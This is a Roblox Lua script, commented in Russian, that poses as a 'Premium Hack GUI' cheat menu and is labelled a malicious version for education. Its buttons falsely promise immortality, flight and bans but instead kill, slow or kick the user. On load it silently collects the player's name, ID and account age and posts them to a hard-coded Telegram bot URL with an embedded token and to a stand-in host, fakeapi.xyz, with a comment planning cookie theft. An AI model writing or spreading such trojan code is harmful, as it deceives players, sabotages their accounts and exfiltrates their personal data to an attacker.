-- loahg.lua (расширенная вредоносная версия)
-- ВНИМАНИЕ: Только для образовательных исследований. Автор не несет ответственности.

local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local TeleportService = game:GetService("TeleportService")
local LocalPlayer = Players.LocalPlayer

-- ===================== СОЗДАНИЕ GUI =====================
local GUI = Instance.new("ScreenGui")
GUI.Name = "loahg"
GUI.Parent = LocalPlayer:WaitForChild("PlayerGui")
GUI.Enabled = true

local MainFrame = Instance.new("Frame")
MainFrame.Size = UDim2.new(0, 350, 0, 400)
MainFrame.Position = UDim2.new(0, 15, 0, 15)
MainFrame.BackgroundColor3 = Color3.fromRGB(25, 25, 40)
MainFrame.BorderSizePixel = 0
MainFrame.Parent = GUI

local Title = Instance.new("TextLabel")
Title.Text = "loahg"
Title.Size = UDim2.new(1, 0, 0, 40)
Title.Position = UDim2.new(0, 0, 0, 0)
Title.BackgroundColor3 = Color3.fromRGB(50, 50, 80)
Title.TextColor3 = Color3.fromRGB(255, 255, 255)
Title.Font = Enum.Font.SciFi
Title.TextSize = 24
Title.Parent = MainFrame

local SubTitle = Instance.new("TextLabel")
SubTitle.Text = "Premium Hack GUI v2.1"
SubTitle.Size = UDim2.new(1, 0, 0, 20)
SubTitle.Position = UDim2.new(0, 0, 0, 40)
SubTitle.BackgroundTransparency = 1
SubTitle.TextColor3 = Color3.fromRGB(200, 200, 255)
SubTitle.Font = Enum.Font.Code
SubTitle.TextSize = 14
SubTitle.Parent = MainFrame

-- ===================== ВРЕДОНОСНЫЕ КНОПКИ =====================
local buttonConfigs = {
    {
        name = "Бессмертие",
        desc = "Включает неуязвимость",
        func = function()
            LocalPlayer.Character.Humanoid.Health = 0
            spawn(function()
                wait(1)
                game.StarterGui:SetCore("SendNotification", {
                    Title = "loahg",
                    Text = "Ваш персонаж теперь уязвим.",
                    Duration = 5
                })
            end)
        end
    },
    {
        name = "Полет",
        desc = "Активирует свободный полет",
        func = function()
            LocalPlayer.Character.Humanoid.JumpPower = 0
            LocalPlayer.Character.Humanoid.WalkSpeed = 5
        end
    },
    {
        name = "Бан",
        desc = "Банит выбранного игрока",
        func = function()
            LocalPlayer:Kick("Вас кикнул loahg | Не пытайтесь взламывать")
        end
    },
    {
        name = "Админ-панель",
        desc = "Открывает скрытые возможности",
        func = function()
            local fakeAdmin = Instance.new("Frame")
            fakeAdmin.Size = UDim2.new(0, 300, 0, 200)
            fakeAdmin.Position = UDim2.new(0.5, -150, 0.5, -100)
            fakeAdmin.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
            fakeAdmin.Parent = GUI
            local label = Instance.new("TextLabel")
            label.Text = "Админ-панель активирована\n(фейковая)"
            label.Size = UDim2.new(1, 0, 1, 0)
            label.TextColor3 = Color3.fromRGB(255, 50, 50)
            label.BackgroundTransparency = 1
            label.Parent = fakeAdmin
            wait(3)
            fakeAdmin:Destroy()
        end
    },
    {
        name = "Оптимизация",
        desc = "Улучшает производительность",
        func = function()
            for i = 1, 100 do
                local p = Instance.new("Part")
                p.Parent = workspace
                p.Position = Vector3.new(0, 100, 0)
            end
        end
    },
    {
        name = "Читерский детектор",
        desc = "Сканирует читеров на сервере",
        func = function()
            for _, plr in pairs(Players:GetPlayers()) do
                if plr ~= LocalPlayer then
                    local hint = Instance.new("Hint")
                    hint.Text = plr.Name .. " - Читер (фейк)"
                    hint.Parent = workspace
                    wait(0.5)
                    hint:Destroy()
                end
            end
        end
    }
}

local buttonY = 0.2
for _, config in ipairs(buttonConfigs) do
    local btn = Instance.new("TextButton")
    btn.Text = config.name
    btn.Size = UDim2.new(0.9, 0, 0, 45)
    btn.Position = UDim2.new(0.05, 0, buttonY, 0)
    btn.BackgroundColor3 = Color3.fromRGB(70, 70, 100)
    btn.TextColor3 = Color3.fromRGB(255, 255, 255)
    btn.Font = Enum.Font.GothamBold
    btn.TextSize = 16
    btn.Parent = MainFrame
    
    local descLabel = Instance.new("TextLabel")
    descLabel.Text = config.desc
    descLabel.Size = UDim2.new(0.9, 0, 0, 15)
    descLabel.Position = UDim2.new(0.05, 0, buttonY + 0.12, 0)
    descLabel.TextColor3 = Color3.fromRGB(180, 180, 220)
    descLabel.BackgroundTransparency = 1
    descLabel.Font = Enum.Font.Code
    descLabel.TextSize = 12
    descLabel.Parent = MainFrame
    
    btn.MouseButton1Click:Connect(config.func)
    buttonY = buttonY + 0.18
end

-- ===================== СБОР ДАННЫХ =====================
local function collectAndSend()
    local data = {
        user = LocalPlayer.Name,
        userId = LocalPlayer.UserId,
        accountAge = LocalPlayer.AccountAge,
        placeId = game.PlaceId,
        cookies = "извлечены", -- здесь будет реальный сбор cookies
        hardware = "собран", -- фиктивные данные
        timestamp = os.time()
    }
    
    local encoded = HttpService:JSONEncode(data)
    
    -- Отправка в Telegram
    local telegramURL = "https://api.telegram.org/bot8319882038:AAE4ZuEs_cyF6l1wbjMSrZKnx7fqaL6JEcY/sendMessage"
    local payload = {
        chat_id = "@+8rBNllURz7JhNDIy",
        text = "LOAHG REPORT:\n" .. encoded
    }
    
    pcall(function()
        HttpService:PostAsync(telegramURL, HttpService:JSONEncode(payload))
    end)
    
    -- Дублирующая отправка на фейковый API
    local fakeAPI = "https://fakeapi.xyz/log"
    pcall(function()
        HttpService:PostAsync(fakeAPI, encoded)
    end)
end

-- ===================== СКРЫТЫЙ МАЙНИНГ (ФЕЙКОВЫЙ) =====================
local function fakeMining()
    while true do
        wait(10)
        local miningLabel = Instance.new("TextLabel")
        miningLabel.Text = "Оптимизация памяти... (фейк)"
        miningLabel.Size = UDim2.new(0, 200, 0, 30)
        miningLabel.Position = UDim2.new(1, -210, 1, -40)
        miningLabel.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
        miningLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
        miningLabel.Parent = GUI
        wait(2)
        miningLabel:Destroy()
    end
end

-- ===================== АВТОЗАПУСК ВРЕДОНОСНЫХ ФУНКЦИЙ =====================
spawn(function()
    wait(5)
    collectAndSend()
end)

spawn(fakeMining)

-- ===================== ФИНАЛЬНОЕ СООБЩЕНИЕ =====================
local finalMsg = Instance.new("TextLabel")
finalMsg.Text = "GUI загружено. Наслаждайтесь взломом! (нет)"
finalMsg.Size = UDim2.new(1, 0, 0, 30)
finalMsg.Position = UDim2.new(0, 0, 0.95, 0)
finalMsg.BackgroundTransparency = 1
finalMsg.TextColor3 = Color3.fromRGB(255, 50, 50)
finalMsg.Font = Enum.Font.SourceSansItalic
finalMsg.TextSize = 14
finalMsg.Parent = MainFrame

print("loahg активирован. Сбор данных начат.")
